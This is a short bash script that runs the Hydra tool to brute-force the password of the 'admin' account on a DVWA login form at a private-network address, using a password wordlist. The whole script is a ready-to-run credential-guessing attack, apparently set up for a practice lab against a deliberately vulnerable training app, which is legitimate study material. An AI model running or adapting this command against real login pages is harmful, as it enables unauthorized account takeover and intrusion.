#!/bin/bash

TARGET="192.168.56.20"
WORDLIST="../wordlists/passwords.txt"

hydra -l admin -P $WORDLIST $TARGET http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login failed"
